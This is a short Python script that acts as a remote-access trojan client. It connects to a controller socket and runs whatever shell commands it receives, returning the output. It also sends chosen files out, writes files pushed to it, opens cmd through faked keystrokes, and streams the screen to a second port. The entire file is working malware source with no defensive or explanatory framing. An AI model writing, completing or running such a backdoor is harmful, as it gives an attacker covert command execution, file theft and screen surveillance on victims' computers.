import socket

import os
import keyboard
import os
from time import sleep
#from vidstream import ScreenShareClient

import shutil
from vidstream import ScreenShareClient

import subprocess

ip = '127.0.0.1'

port = 8080

try:
 s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
#s.settimeout(10)
 s.connect((ip,port))
except:
 print("connection distrubted or disconnect")

while True :
  try:
     
     command = s.recv(1024).decode()
        
     output = subprocess.getoutput(command)
     s.sendall(output.encode())
     print("Sent output:", output)

     if command == "hack":
             #command = s.recv(1024).decode()
             keyboard.press_and_release("left windows +R")
             sleep(0.1)
             keyboard.write("cmd")
             sleep(0.1)
             keyboard.press_and_release("enter")
     if command == "download":
       #command = s.recv(1024).decode()
       t = s.recv(1024).decode()
       #print(t)
       #size = os.path.getsize(t)
       #print(size)
       #s.send(str(size).encode())
       f = open(t,'rb')
       p = f.read()
       s.sendall(p)
       print(p)
       f.close()

     if command == "echo":
             pat = s.recv(1024).decode()
             output = subprocess.getoutput(pat)
      
             print("Sent output:", output)
        
     if  command == "file":
         #si = s.recv(1024)
         
         #print(gh)
        
         g = s.recv(1024).decode()
         #sleep(15)
         cv = open(g ,'wb') 
         x = s.recv(1024)
         cv.write(x)
         cv.close()

     if command == "screen":
        client3 = ScreenShareClient('127.0.0.1', 9999)

        client3.start_stream()


  except:
       print("error")
                
       
       
       
       
    
    
  
